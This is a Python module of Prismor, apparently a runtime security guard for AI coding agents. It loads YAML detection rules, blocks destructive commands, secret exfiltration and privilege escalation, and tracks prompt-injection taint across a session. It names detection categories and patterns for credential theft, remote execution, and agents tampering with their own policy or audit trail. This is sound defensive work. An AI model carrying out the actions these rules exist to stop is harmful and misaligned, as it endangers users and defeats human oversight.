"""YAML-based policy engine for Prismor.

Loads detection rules from default_policy.yaml, merges with project-level
overrides from .prismor/policy.yaml, compiles regex patterns, and
evaluates events.
"""
from __future__ import annotations

import ast
import dataclasses
import json
import os
import re
import shlex
import stat
import sys
import time
import unicodedata
from contextvars import ContextVar
from itertools import islice, zip_longest
from pathlib import Path
from typing import Iterable, Any, Dict, List, Optional, Set, Tuple
from urllib.parse import unquote, urlparse

from prismor.runtime import perf as _perf
from prismor.runtime.command_facts import FACT_RULES, expanded, parse_python, rule_hits
from prismor.runtime.egress import EgressPolicy, _assigned_values, _expand_shell_vars, _fill_literal_vars, _substitute_vars
from prismor.runtime.data_boundary import DataBoundaryPolicy
from prismor.runtime.pii import PiiSettings, screen_event as _screen_pii

try:
    import yaml
except ImportError:
    sys.stderr.write(
        "\n"
        "FATAL: PyYAML is required but not installed.\n"
        "  The policy engine cannot load any rules without it.\n"
        "  All security checks will be non-functional.\n"
        "\n"
        "  Install with:  pip3 install pyyaml\n"
        "           or:   apt-get install python3-yaml\n"
        "\n"
    )
    raise SystemExit(1)


_DEFAULT_POLICY_PATH = Path(__file__).parent / "default_policy.yaml"

# Internal layer names (rule ``_layer``) -> what telemetry and the console call them.
_LAYER_NAMES = {"default": "builtin", "pack": "pack", "user": "local", "project": "project",
                "remote": "org", "exemption": "repo_exemption"}

# Layers a developer (or an agent on their machine) can write. On a rule the
# signed org policy sets, these may tighten but never loosen.
_LOCAL_LAYERS = frozenset({"user", "system", "project"})

# Rules that cannot be disabled or weakened by project-level policy overrides.
# These protect against the most dangerous attack patterns (destructive commands,
# credential exfiltration, reverse shells) and against disabling Prismor itself.
# A project-level .prismor/policy.yaml that tries to set enabled: false
# on any of these rule IDs will be ignored with a warning.
_NON_OVERRIDABLE_RULE_IDS = frozenset({
    "destructive-command",
    "secret-exfiltration",
    "rce-canary",
    "privilege-escalation",
    "dos-resource-exhaustion",
    # The signed audit trail is evidence — a policy override that disables
    # this rule would let an agent erase its own history undetected.
    "audit-trail-tampering",
    "tool-category-crossover",
    # An override that disables memory-integrity checking would let a
    # poisoned .prismor/policy.yaml also disable detection of itself.
    # See FIX_PLAN.md §3.5.
    "memory-integrity-mismatch",
    # Self-protection rules; see _SELF_PROTECTION_RULE_IDS below. Listed here so
    # no overlay can disable or weaken them, and listed there so the opt-in
    # floor of an explicit-selection policy cannot leave them observing.
    # (Keep apostrophes out of comments inside this literal: prismor-web
    # generates its copy of the floor by parsing this frozenset, and a quote
    # character splits the parse — see scripts/generate-default-policy-rules.js.)
    "agent-config-tampering",
    "agent-config-tampering-path",
    "prismor-self-edit",
    "prismor-package-tampering",
    "prismor-package-tampering-shell",
})

# Categories that must stay in settings.block_categories no matter what an
# override layer says. Without this clamp, an override that *replaces* the
# block_categories list could silently downgrade core protections from block
# to observe even with every core rule still "enabled".
_CORE_BLOCK_CATEGORIES = frozenset({
    "destructive_command",
    "secret_exfiltration",
    "remote_execution",
    "rce_canary",
    "privilege_escalation",
    "dos_resource_exhaustion",
    "lethal_trifecta",
})

# Rules by which Prismor guards *itself*: its hook wiring, its policy files,
# its audit trail, and the credential/grant that gate agent self-edit. These
# always enforce — they are not a policy choice about what the agent may do to
# the machine, they are what keeps every other choice honest. In particular
# they are exempt from the opt-in floor of an explicit-selection policy
# (settings.selection: explicit), because a selection screen that let the user
# switch off "the agent may not rewrite its own policy" would make every other
# selection on that screen meaningless.
#
# The one thing that lifts them is a password-verified unlock window
# (prismor unlock — see runtime/unlock.py), checked at dispatch, never here.
_SELF_PROTECTION_RULE_IDS = frozenset({
    "agent-config-tampering",
    "agent-config-tampering-path",
    "prismor-self-edit",
    "audit-trail-tampering",
    "memory-integrity-mismatch",
    # The installed package and the interpreter startup files the hook loads.
    "prismor-package-tampering",
    "prismor-package-tampering-shell",
})

# Recommended (`setup --recommended`) on top of the floor, but still overridable:
# a repo that legitimately prints a credential file or registers an autostart
# entry can relax these with `prismor allow`, unlike floor rules. The metadata
# rules hand out machine credentials in one request, yet their category
# (reconnaissance) is not core, so without this they only warned; they stay
# retunable from the console (observe, off, drop one host).
_RECOMMENDED_RULE_IDS = frozenset({
    "secret-file-shell-read",
    "persistence-windows-autorun",
    "cloud-metadata-ssrf",
    "mcp-arg-metadata-endpoint",
    "agent-mailbox-tampering",
    "agent-mailbox-tampering-shell",
})

# Recommended rules that ask the user (step_up) instead of blocking: actions an
# agent legitimately takes, but too destructive to run unseen. `setup
# --recommended` writes them with `action: step_up`. Field test: each of these
# was detected at HIGH but ran without a prompt under --recommended.
_RECOMMENDED_ASK_RULE_IDS = frozenset({
    "datastore-destroy",
    "iac-destroy",
    "persistence-shell-profile",
    "ci-workflow-remote-exec",
    "agent-instruction-tampering",
})

# Self-protection rules whose jurisdiction is strictly THIS machine: they guard
# Prismor's own policy file, unlock credential, and the agent hook config. When
# one of them matches inside an ssh/docker/kubectl payload, the thing being
# edited is a different install with its own policy, so the finding is reported
# but not blocked. See shell_context.is_remote_payload (issue #344).
#
# Not a floor constant and deliberately not parsed by prismor-web: it narrows
# nothing an overlay can reach, it only decides local-vs-remote for a match that
# already fired.
_LOCAL_JURISDICTION_RULE_IDS = frozenset({
    "prismor-self-edit",
    "agent-config-tampering",
    "agent-config-tampering-path",
    "audit-trail-tampering",
    "prismor-package-tampering-shell",
})


def _local_jurisdiction(rule_id: str) -> bool:
    # A mode's `commands.deny`/`ask` lists decide what may run on THIS host
    # (modes.yaml: "this mode decides whether a command may run"). `sudo` or
    # `pip install` inside an ssh payload runs on a box with its own policy.
    return rule_id in _LOCAL_JURISDICTION_RULE_IDS or (
        rule_id.startswith("mode-") and rule_id.endswith("-commands")
    )


# Rules whose patterns describe SHELL syntax (a command word and its flags,
# pipes, redirects) rather than a path or an API. Inside a Python heredoc
# script that cannot execute strings, such a match is Python source text --
# `s.replace("rm -rf build", ...)` -- not a command. Path- and API-shaped rules
# (vault/secret paths, /etc/sudoers, urllib fetches) stay out: Python really
# does open those. See shell_context.is_inert_script_literal.
_SHELL_SYNTAX_RULE_IDS = frozenset({
    "docker-push",
    "destructive-command",
    "dos-resource-exhaustion",
    "remote-execution",
    "rce-canary",
    "cargo-publish",
    "git-remote-hijack",
    "nudge-git-force-push",
    "git-branch-force-delete",
    "git-clean-force",
    "git-reset-hard",
    "git-stash-delete",
    "npm-publish",
    "twine-upload",
    "gem-push",
    "pkg-install-from-url",
    "secret-exfiltration",
    "credential-aggregation",
    "credential-staging",
    "agent-config-tampering",
    "prismor-self-edit",
    "iac-destroy",
    "persistence-shell-profile",
    "recursive-delete-home",
    # Its command words (the add-user tools, setuid chmod, setcap) are text
    # inside a Python literal; its sudoers path is not: see _LIVE_SCRIPT_PATHS.
    "privilege-escalation",
})
# The exact spellings that show Prismor's settings and change nothing. In code,
# not in the rule: a pattern that skips them no longer finds them in a note, and
# the check that knows a note then has nothing to excuse. Only as a command of
# its own: `xargs` could add words after it.
_SHOWS_STATE_RE = re.compile(
    r"(?:^|[;&|(`\n])[ \t]*(?:(?:do|then|else|\{)[ \t]+)?(?P<shows>(?:prismor|immunity)[ \t]+"
    r"(?:unlock[ \t]+--status|allow[ \t]+--list(?:[ \t]+--workspace(?:=|[ \t]+)(?P<q>['\"]?)[\w.~/${}-]+(?P=q))?"
    r"|cloak[ \t]+hosts[ \t]+\w[\w.-]*)(?:[ \t]*\d?>(?:&[12]|[ \t]*/dev/null))*)[ \t]*(?=$|[;|\n)`]|&(?!>))")
# Rules that tie a saved download to a later run. See saved_downloads.py.
DOWNLOAD_RULE_IDS = frozenset({"remote-execution", "fetch-then-execute"})
# Paths a shell-syntax rule also names, which a Python script really opens:
# a match on one inside a script literal stays live.
_LIVE_SCRIPT_PATHS = {"privilege-escalation": re.compile(r"/etc/sudoers")}
# Self-protection rules carry bare PATH patterns too (unlock.json, pause.key,
# the dashboard API). A Python literal that IS one of those paths is a file the
# script really opens, so it stays live. Shell-shaped text in a literal --
# `"rm ~/.prismor/prismor.db"`, `"> .claude/settings.json"`, a backticked
# `prismor pause` -- is only printed or compared, and may be read as text.
_SELF_PROTECTION_PATH_MATCH = re.compile(
    r"^[^\s>`|;&]*(?:\.(?:json|key|db|lock|tmp|ya?ml|toml)\b|mcp-tool-pins/|/api/|\.prismor/|PRISMOR_EVAL_URL)[^\s]*$",
    re.IGNORECASE,
)


_CONFIG_GUARD_RULE_IDS = frozenset({"agent-config-tampering", "agent-config-tampering-path"})
_GUARDED_CONFIG_PATH = re.compile(
    r"[^\s;&|<>\"'=]*\.(?:prismor(?:-warden)?/policy\.yaml|claude/settings(?:\.local)?\.json)"
)
_SHELL_ASSIGNMENT = re.compile(
    r"(?:^|[\s;&|(])(?:export\s+)?([A-Za-z_][A-Za-z0-9_]*)=(\"[^\"\n]*\"|'[^'\n]*'|[^\s;&|]*)"
)
_TEMP_ROOTS = ("/tmp/", "/private/tmp/", "/var/tmp/", "/var/folders/", "/private/var/folders/")  # prefixes to recognise, never written  # nosec B108


def _throwaway_config_path(path: str, assignments: Dict[str, str], workspace: Optional[Path]) -> bool:
    """True when a guarded config file (a Prismor policy, Claude settings)
    sits in a scratch rig under a temp dir -- a test install being set up --
    rather than one that governs this agent: not under the workspace, this
    PRISMOR_HOME or $HOME. Only on positive evidence: any variable the same
    command does not assign keeps the path unresolved, and so guarded."""
    path = _expand_assigned(path, assignments)
    if "$" in path or "`" in path or not path.startswith("/"):
        return False
    real = os.path.normpath(path)
    if not any(real.startswith(root) for root in _TEMP_ROOTS):
        return False
    from prismor.runtime.store import prismor_home
    from prismor.runtime.paths import is_within
    for governing in (workspace, prismor_home(), Path.home()):
        if governing is not None and is_within(real, governing):
            return False
    return True


def _throwaway_config_match(command: str, match_text: str, workspace: Optional[Path]) -> bool:
    paths = _GUARDED_CONFIG_PATH.findall(match_text)
    if not paths:
        return False
    assignments = _shell_assignments(command)
    return all(_throwaway_config_path(p, assignments, workspace) for p in paths)


def _expand_assigned(path: str, assignments: Dict[str, str]) -> str:
    """Substitute `$X`/`${X}` the same command assigned; others stay as-is.
    A path that grows too large comes back as written: its `$` keeps it guarded."""
    out = path
    for _ in range(3):  # `S=/tmp/x; W=$S/ws` -- one level of indirection each pass
        out, too_large = _substitute_vars(out, assignments)
        if too_large:
            return path
    return out


def _shell_assignments(command: str) -> Dict[str, str]:
    """Variables a command assigns exactly once (a reassigned one is ambiguous:
    which value a use sees depends on order, so it stays unresolved)."""
    assignments: Dict[str, str] = {}
    reassigned: Set[str] = set()
    for k, v in _SHELL_ASSIGNMENT.findall(command):
        if k in assignments:
            reassigned.add(k)  # which value a use sees depends on order; stay guarded
        assignments[k] = v[1:-1] if v[:1] in "\"'" else v
    for k in reassigned:
        del assignments[k]
    return assignments


_APPROVALS_NAME = re.compile(r"approvals\.(?:json|lock|tmp)", re.IGNORECASE)
_PATH_TOKEN_STOP = " \t\n;&|<>\"'`()="


def _foreign_approvals_path(text: str, start: int, end: int) -> bool:
    """prismor-self-edit on a file merely NAMED approvals.json (issue #928):
    `prismor approvals list --json > /tmp/x/approvals.json` is a scratch copy,
    not the queue. Inert only for an absolute path that resolves outside
    PRISMOR_HOME, and only when the text never names the home at all, so
    `cp /tmp/x/approvals.json ~/.prismor/` stays live."""
    if not _APPROVALS_NAME.fullmatch(text[start:end]):
        return False
    from prismor.runtime.store import prismor_home
    from prismor.runtime.paths import is_within
    home = prismor_home()
    lowered = text.lower()
    if ".prismor" in lowered or "prismor_home" in lowered or str(home).lower() in lowered:
        return False
    i = start
    while i > 0 and text[i - 1] not in _PATH_TOKEN_STOP:
        i -= 1
    # `S=/tmp/x; ... > $S/approvals.json` is how agents write scratch paths.
    token = _expand_assigned(text[i:end], _shell_assignments(text))
    if "$" in token or "`" in token or not token.startswith("/"):
        return False  # relative, ~ or an unknown variable: could be the home
    return not is_within(token, home)


_IPV4 = re.compile(r"\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b")
_SSH_FAMILY = frozenset({"ssh", "scp", "sftp", "rsync"})


def _ssh_config_hosts() -> Set[str]:
    """Host/HostName values from the user's ~/.ssh/config."""
    try:
        text = (Path.home() / ".ssh" / "config").read_text(encoding="utf-8", errors="replace")
    except OSError:
        return set()
    hosts: Set[str] = set()
    for line in text.splitlines():
        parts = line.split()
        if len(parts) > 1 and parts[0].lower() in ("host", "hostname"):
            hosts.update(parts[1:])
    return hosts


def _configured_ssh_ip_match(match_text: str) -> bool:
    """raw-ip-outbound on `ssh ubuntu@<ip>` where <ip> is already a host in
    ~/.ssh/config: the same box `ssh <alias>` reaches, which the rule never
    sees. Every IP in the match must be configured, so `ssh <own-ip> 'curl
    <other-ip>'` stays guarded."""
    words = match_text.split(None, 1)
    if not words or os.path.basename(words[0]) not in _SSH_FAMILY:
        return False
    ips = set(_IPV4.findall(match_text))
    return bool(ips) and ips <= _ssh_config_hosts()


def _shell_syntax_rule(rule_id: str) -> bool:
    return rule_id in _SHELL_SYNTAX_RULE_IDS or (
        rule_id.startswith("mode-") and rule_id.endswith("-commands")
    )

# Canonical field for each event type when 'fields' is not specified in the rule.
# Fields that hold one statement or one value per line. See CompiledRule.flags.
_LINE_FIELDS = frozenset({"command", "path", "url"})

_DEFAULT_FIELDS: Dict[str, List[str]] = {
    "rate_limit": ["content"],
    "mcp_repeat": ["content"],
    "mcp_tools": ["content"],
    "spend_budget": ["content"],
    "stream_spend_budget": ["content"],
    "model_policy": ["content"],
    "mcp_allowlist": ["content"],
    "shell": ["command"],
    "file_read": ["path"],
    "file_write": ["path"],
    "network": ["url"],
    "prompt": ["combined_text"],
    "tool_result": ["combined_text"],
    # Project-memory files (CLAUDE.md/AGENTS.md) auto-loaded at session start.
    # Their directives are untrusted the same way tool output is, so they match
    # against the same combined_text field. See issue #155.
    "memory": ["combined_text"],
    "skill_manifest": ["combined_text"],
    # Charter (prompt/description) handed to a spawned subagent. Untrusted
    # instruction text that will drive an autonomous agent, so it is scanned
    # like tool output — see _UNTRUSTED_CONTENT_ALIASES below.
    "subagent_spawn": ["combined_text"],
    # Synthetic type for ad-hoc validation of arbitrary agent I/O
    # (PolicyEngine.check_text / `prismor check --type text`). It has no rules
    # of its own; evaluate() routes it through the agent-I/O content rules.
    # See PrismorSec/prismor#163.
    "text": ["combined_text"],
    # A GUI agent operating an on-screen control (click, key press, typing).
    # The canonical field is the control's accessibility label because that is
    # what names the act — "Send", "Buy now", "Delete account". The role
    # (ax_role), owning app (app_name) and text about to be committed
    # (typed_text) are matchable but secondary: a rule that matches on the role
    # catches a password box whatever it is labelled, and one that matches on
    # the app catches a whole surface, but neither answers "what does pressing
    # this do?", which is the question a GUI guardrail is asking.
    "ui_action": ["control_label"],
}

# Default field(s) checked by a rule that opts in via the `mcp` event-type
# alias (event_types: [mcp]) without naming its own `fields`. Matching on the
# full `mcp__server__tool` tag is the common case ("block/approve calls to this
# MCP tool"); rules wanting to inspect arguments name fields explicitly
# (outbound_payload for remote servers, response for local stdio).
_MCP_ALIAS_DEFAULT_FIELDS: List[str] = ["tool_name"]

# Rule event-types a synthetic "text" check is evaluated against.
_TEXT_CONTENT_TYPES = frozenset({"prompt", "tool_result"})

# Fields whose values are URLs or request bodies: the fold fallback also
# percent-decodes these, so `%EF%BD%90asswd` and `%00` meet the same rules
# as the characters they encode. Not commands: `%` there is printf/date syntax.
_PCT_DECODE_FIELDS = frozenset({"url", "outbound_payload", "mcp_args"})

# Event sources whose content is untrusted and must be scrutinized by every
# content rule that scrutinizes tool output. `memory` (CLAUDE.md/AGENTS.md,
# loaded at session start) is folded in here so no rule can silently exempt the
# project-memory source from block-category evaluation (issue #155).
_UNTRUSTED_CONTENT_ALIASES: Dict[str, set[str]] = {
    # file_read/network carry the tool's output as `response` after the call
    # (hooks._attach_tool_result) and nothing before it, so a Read or WebFetch
    # result is screened like any other tool output.
    # ponytail: shell output is left out — replaying st3ve's store, 1.6% of it
    # (mostly grep/sed of code) tripped prompt-injection vs ~0.3% of reads.
    # Add "shell" once the rule can tell an agent's own code search from a file.
    "tool_result": {"memory", "subagent_spawn", "file_read", "network"},
}

# Human-readable provenance tag attached to each finding, so telemetry and the
# dashboard can attribute an action to where its authorizing instruction came
# from (live user turn, untrusted tool output, or project memory). Issue #155.
_EVENT_SOURCE: Dict[str, str] = {
    "prompt": "user_prompt",
    "tool_result": "tool_output",
    "memory": "project_memory",
    "memory_integrity": "memory_integrity",
}


# Semantic-guard findings are titled by what the judge found, not all as
# "prompt injection": a subagent brief that reads and reports .env is
# credential exfiltration. The prismor-web dashboard maps older titles the same way.
_SEMANTIC_LABELS = {
    "credential_exfiltration": "Credential exfiltration",
    "prompt_disclosure": "Prompt disclosure",
    "security_bypass": "Security bypass",
    "privilege_escalation": "Privilege escalation",
    "social_engineering": "Social engineering",
    "jailbreak": "Jailbreak attempt",
    "in_content_injection": "Prompt injection in content",
}


def _semantic_title(sem_cat: Any, score: float, subagent: bool) -> str:
    label = _SEMANTIC_LABELS.get(str(sem_cat), "Prompt injection")
    where = "in subagent prompt" if subagent else "detected"
    return f"{label} {where} (semantic guard, score {score:.2f})"


def is_subagent_prompt(event: Dict[str, Any]) -> bool:
    """A returned subagent message on a prompt hook, never a human exemption.

    Recognize protocol tag boundaries, not arbitrary mentions or claimed source
    fields. A wrapper only removes human trust; it does not exempt other rules.
    """
    if event.get("type") != "prompt" or event.get("agent_event") not in ("UserPromptSubmit", "beforeSubmitPrompt"):
        return False
    text = str(event.get("prompt") or "").lstrip()
    return any(text.startswith(tag) and (len(text) == len(tag)
               or text[len(tag)] == ">" or text[len(tag)].isspace())
               for tag in ("<agent-message", "<task-notification"))


def is_user_prompt(event: Dict[str, Any]) -> bool:
    """Only the normalized human prompt hook gets principal-origin trust."""
    return (event.get("type") == "prompt"
            and event.get("agent_event") in ("UserPromptSubmit", "beforeSubmitPrompt")
            and not is_subagent_prompt(event))


def _event_source(event: Dict[str, Any]) -> str:
    if is_subagent_prompt(event):
        return "tool_output"
    event_type = str(event.get("type", ""))
    return _EVENT_SOURCE.get(event_type, event_type)


# Provenance stamped on a finding raised from the body of a script the agent
# executes, rather than from the command text itself (PrismorSec/prismor#27).
_SCRIPT_SOURCE = "executed_script"


def is_floor_protected_rule(
    rule_id: str,
    default_rule: Optional[Dict[str, Any]] = None,
) -> bool:
    """Return whether a rule is part of Prismor's non-disableable safety floor.

    The floor is keyed both by explicit rule id and by core block category so
    newly-added core rules inherit the protection even if their ids have not
    yet been hand-listed.
    """
    return rule_id in _NON_OVERRIDABLE_RULE_IDS or (
        default_rule is not None
        and default_rule.get("category") in _CORE_BLOCK_CATEGORIES
    )


# What a policy pack may set on a rule that already exists: tightening only.
_PACK_TIGHTEN_KEYS = frozenset({"id", "mode", "severity", "add_patterns"})


def pack_rule_problem(rule: Any, existing: Optional[Dict[str, Any]]) -> Optional[str]:
    """Why a policy-pack rule entry must be rejected, or None when it is fine.

    A pack may define a new rule (a complete definition under an unused id) or
    tighten a built-in one: ``mode: enforce``, a higher ``severity``, extra
    ``add_patterns``. It may never redefine, disable or loosen a built-in, and
    never touch the safety floor or self-protection rules at all.
    """
    if not isinstance(rule, dict) or not rule.get("id"):
        return "rule entry needs an id"
    rid = str(rule["id"])
    if existing is None:
        missing = [k for k in ("severity", "category", "title", "event_types") if k not in rule]
        if "patterns" not in rule and not rule.get("when"):
            missing.append("patterns")
        return f"new rule '{rid}' is incomplete (missing {', '.join(missing)})" if missing else None
    if existing.get("_layer") == "pack":
        return f"rule '{rid}' is already defined by policy pack '{existing.get('_pack')}'"
    if rid in _SELF_PROTECTION_RULE_IDS or is_floor_protected_rule(rid, existing):
        return f"rule '{rid}' is a floor/self-protection rule; packs cannot change it"
    extra = sorted(set(rule) - _PACK_TIGHTEN_KEYS)
    if extra:
        return (f"rule id '{rid}' collides with a built-in rule (a pack may only set "
                f"mode: enforce, a higher severity and add_patterns on it; got {', '.join(extra)})")
    if "mode" in rule and str(rule["mode"]).lower() != "enforce":
        return f"rule '{rid}': a pack may only raise mode to enforce"
    if "severity" in rule and (_SEVERITY_RANK.get(str(rule["severity"]).lower(), -1)
                               <= _SEVERITY_RANK.get(str(existing.get("severity", "")).lower(), -1)):
        return f"rule '{rid}': a pack may only raise severity (built-in is {existing.get('severity')})"
    return None


def is_self_protection_rule(rule_id: str) -> bool:
    """Return whether a rule is one by which Prismor guards itself.

    These are the rules an explicit-selection policy may not leave in observe,
    and that `prismor allow` refuses to touch even inside an unlock window.
    """
    return rule_id in _SELF_PROTECTION_RULE_IDS


_IDENT_RE = re.compile(r"[A-Za-z_][A-Za-z0-9_.\-]{2,63}")
_MAX_INJECTED_NAMES = 4000


class _TaintStore:
    """Per-session taint state persisted across hook invocations.

    Tracks whether a prompt injection was detected in the current session
    so that subsequent network calls can be escalated to CRITICAL regardless
    of their destination. Stored in Prismor's central workspace state dir.
    """

    def __init__(self, workspace: Path, session_id: str) -> None:
        safe = "".join(
            c if c.isalnum() or c in "._-" else "_" for c in session_id
        )
        from prismor.runtime.store import get_data_dir

        self._path = get_data_dir(workspace) / "taint" / f"{safe}.json"
        self.injection_detected: bool = False
        self.injection_event_index: Optional[int] = None
        # What was read when the mark was set (`Read bench.py`), for the block message.
        self.injection_source: str = ""
        self.seen_domains: set = set()
        # Doc/skill provenance: every external instruction source this session
        # loaded ({kind, ref, host, index}), and every binary it installed. Used
        # to annotate and (one rung) escalate data-boundary findings — see
        # data_boundary.DataBoundaryPolicy.evaluate. Append-only like the rest.
        self.sources: list = []
        self.installed: set = set()
        # Identifier tokens of the text that tainted the session; read by
        # settings.injection_gating scope "named".
        self.injected_names: set = set()
        self.injection_flagged: bool = False
        # What raised the flag, and what a person was asked about it. See clear_flag.
        self.flag: Dict[str, Any] = {}
        self._load()

    def _load(self) -> None:
        if not self._path.exists():
            return
        try:
            data = json.loads(self._path.read_text(encoding="utf-8"))
            self.injection_detected = bool(data.get("injection_detected", False))
            self.injection_event_index = data.get("injection_event_index")
            self.injection_flagged = bool(data.get("injection_flagged", False))
            self.flag = data["flag"] if isinstance(data.get("flag"), dict) else {}
            self.injection_source = str(data.get("injection_source") or "")
            self.seen_domains = set(data.get("seen_domains", []))
            self.sources = [x for x in data.get("sources", []) if isinstance(x, dict)]
            self.installed = set(data.get("installed", []))
            self.injected_names = set(data.get("injected_names", []))
        except Exception:
            pass

    def _update(self, **fields: Any) -> None:
        """Merge ``fields`` into the session's taint file under an exclusive lock.

        Taint is monotonic — it is only ever set, never cleared — so merging
        with OR/union semantics is safe under concurrency and never resurrects
        state a writer intended to drop. (The injection_gating flag is the one
        exception, and does not go through here: see ``_edit_flag``.) Concurrent subagents write this file
        from separate processes; an unlocked read-modify-write silently drops
        an injection flag, which is a fail-open.
        """
        from prismor.runtime.store import locked_json_update

        try:
            with locked_json_update(self._path) as state:
                if fields.get("injection_detected"):
                    state["injection_detected"] = True
                    index = fields.get("injection_event_index")
                    prior = state.get("injection_event_index")
                    if isinstance(index, int) and (
                        not isinstance(prior, int) or index < prior
                    ):
                        state["injection_event_index"] = index
                        state["injection_source"] = str(fields.get("injection_source") or "")
                domain = fields.get("domain")
                if domain:
                    domains = state.get("seen_domains")
                    if not isinstance(domains, list):
                        domains = []
                    if domain not in domains:
                        domains.append(domain)
                    state["seen_domains"] = sorted(domains)
                source = fields.get("source")
                if isinstance(source, dict):
                    sources = state.get("sources")
                    if not isinstance(sources, list):
                        sources = []
                    sources.append(source)
                    state["sources"] = sources[-50:]
                names = fields.get("injected_names")
                if names:
                    have = state.get("injected_names")
                    if not isinstance(have, list):
                        have = []
                    state["injected_names"] = sorted(set(have) | set(names))[:_MAX_INJECTED_NAMES]
                installed = fields.get("installed")
                if installed:
                    have = state.get("installed")
                    if not isinstance(have, list):
                        have = []
                    state["installed"] = sorted(set(have) | set(installed))
        except Exception:
            # Never break the tool call being screened over a taint write.
            pass

    def mark_injection(self, event_index: int, source: str = "") -> None:
        self.injection_detected = True
        self.injection_event_index = event_index
        self.injection_source = source
        self._update(injection_detected=True, injection_event_index=event_index, injection_source=source)

    # ── settings.injection_gating flag ────────────────────────────────────
    # Unlike the taint above, a person can clear this one. ``flag`` holds:
    #   seq   which flag this is; goes up with every newly flagged text
    #   from  the tool whose output raised it
    #   seen  hashes of flagged texts, so re-analysing (or re-reading) the same
    #         text never re-locks a session a person has cleared
    #   asks  prompt key -> the seq that person was shown

    def _edit_flag(self, edit: Any) -> Any:
        """Run ``edit(state)`` on the stored flag, under the lock. Raises on failure."""
        from prismor.runtime.store import locked_json_update
        with locked_json_update(self._path) as state:
            if not isinstance(state.get("flag"), dict):
                state["flag"] = {}
            result = edit(state)
            self.injection_flagged = bool(state.get("injection_flagged"))
            self.injected_names = set(state.get("injected_names") or [])
            self.flag = state["flag"]
        return result

    def mark_flagged(self, text: str = "", source: str = "") -> None:
        """An injection check fired on ingested content: lock the session."""
        import hashlib
        digest = hashlib.sha256((text or "").encode("utf-8", "replace")).hexdigest()

        def edit(state: Dict[str, Any]) -> None:
            flag = state["flag"]
            seen = flag.setdefault("seen", [])
            if digest in seen:
                return
            flag["seen"] = (seen + [digest])[-200:]
            flag["seq"] = int(flag.get("seq") or 0) + 1
            flag["from"] = str(source or "")[:120]
            state["injection_flagged"] = True
        try:
            self._edit_flag(edit)
        except Exception:
            self.injection_flagged = True   # at least this call is gated

    def ask_to_clear(self, key: str) -> None:
        """A person is about to be asked, under ``key``, about the current flag."""
        def edit(state: Dict[str, Any]) -> None:
            asks = state["flag"].setdefault("asks", {})
            # First ask wins: a repeat of the same prompt does not cover a flag
            # raised after the person was shown it.
            asks.setdefault(key, state["flag"].get("seq"))
            for old in list(asks)[:-50]:
                del asks[old]
        try:
            self._edit_flag(edit)
        except Exception:
            pass    # the call then runs once and the session stays locked

    def clear_flag(self, key: str) -> bool:
        """The person asked under ``key`` said yes: unlock, if nothing new was flagged since."""
        if not self.injection_flagged or key not in (self.flag.get("asks") or {}):
            return False

        def edit(state: Dict[str, Any]) -> bool:
            flag = state["flag"]
            asked = (flag.get("asks") or {}).pop(key, None)
            if asked is None or asked != flag.get("seq"):
                return False
            state["injection_flagged"] = False
            state["injected_names"] = []
            return True
        try:
            return bool(self._edit_flag(edit))
        except Exception:
            return False

    def add_injected_names(self, text: str) -> None:
        names = {m.lower() for m in _IDENT_RE.findall(text or "")}
        names = set(sorted(names)[:_MAX_INJECTED_NAMES])
        self.injected_names |= names
        self._update(injected_names=sorted(names))

    def add_domain(self, domain: str) -> None:
        self.seen_domains.add(domain.lower())
        self._update(domain=domain.lower())

    def is_new_domain(self, domain: str) -> bool:
        return domain.lower() not in self.seen_domains

    def add_source(self, kind: str, ref: str, host: str, event_index: int) -> None:
        src = {"kind": kind, "ref": ref[:300], "host": (host or "").lower(), "index": event_index}
        self.sources.append(src)
        self._update(source=src)

    def add_installed(self, names: Iterable[str]) -> None:
        names = {str(n).lower() for n in names if n}
        if not names:
            return
        self.installed |= names
        self._update(installed=sorted(names))

    def latest_source(self, event_index: int, window: int = 25) -> Optional[Dict[str, Any]]:
        """Freshest doc/skill source within ``window`` events, or None (decayed)."""
        for src in reversed(self.sources):
            idx = src.get("index")
            if isinstance(idx, int) and event_index - idx > window:
                return None
            return src
        return None


class InMemoryTaintStore:
    """Session taint held in memory for the life of one evaluation batch.

    Same surface as :class:`_TaintStore`, minus the disk. Exists for callers
    that have no local box to persist to and instead reconstruct the session by
    replaying its history in one pass — the hosted inference-hook channel, where
    the full transcript is re-sent every turn (see ``inference_hook.py``).
    Instantiate one per request and share it across the fanned events so an
    injection found in an earlier ``tool_result`` still escalates a later
    ``network`` event, exactly as the on-disk store would across hook calls.

    Deliberately not a subclass: ``_TaintStore.__init__`` resolves a data dir
    and reads a file, which is precisely what this avoids.
    """

    def __init__(self) -> None:
        self.injection_detected: bool = False
        self.injection_event_index: Optional[int] = None
        self.injection_source: str = ""
        self.seen_domains: set = set()
        self.sources: list = []
        self.installed: set = set()
        self.injected_names: set = set()
        self.injection_flagged: bool = False

    def _update(self, **fields: Any) -> None:
        """No disk: the attribute writes in the shared methods are the whole store."""

    def mark_flagged(self, text: str = "", source: str = "") -> None:
        self.injection_flagged = True

    # A hosted or replayed batch has nobody to ask, so nothing clears the flag.
    def ask_to_clear(self, key: str) -> None:
        pass

    def clear_flag(self, key: str) -> bool:
        return False

    # Doc/skill provenance, shared verbatim with the disk store so the two can't
    # drift — data-boundary screening calls these and silently skipped itself
    # when they were missing (GHSA-5vjv-5xrf-37jj).
    add_source = _TaintStore.add_source
    add_installed = _TaintStore.add_installed
    add_injected_names = _TaintStore.add_injected_names
    latest_source = _TaintStore.latest_source

    def mark_injection(self, event_index: int, source: str = "") -> None:
        self.injection_detected = True
        # Monotonic + earliest-wins, matching the persistent store: taint is
        # only ever set, and the index points at the first poisoned event.
        if not isinstance(self.injection_event_index, int) or event_index < self.injection_event_index:
            self.injection_event_index = event_index
            self.injection_source = source

    def add_domain(self, domain: str) -> None:
        self.seen_domains.add(domain.lower())

    def is_new_domain(self, domain: str) -> bool:
        return domain.lower() not in self.seen_domains


# Program source where an HTML comment or a hidden style is a string like any
# other. Not JavaScript, TypeScript, PHP or templates: those carry real markup.
_NO_MARKUP_SUFFIXES = frozenset({
    ".py", ".pyi", ".sh", ".bash", ".zsh", ".rb", ".go", ".rs", ".c", ".h",
    ".cc", ".cpp", ".hpp", ".java", ".kt", ".swift",
})


def _reads_local_source(event: Dict[str, Any], workspace: Optional[Path]) -> bool:
    """Whether this event is a file tool reading a program's source from disk.

    "Hidden in an HTML comment" is a strong sign on a page, because a person
    looking at it would not see the text. In ``bench.py`` nothing is hidden, and
    the same words without the comment marks never marked a session, so the
    marks alone must not (one test script stopped every later web lookup).
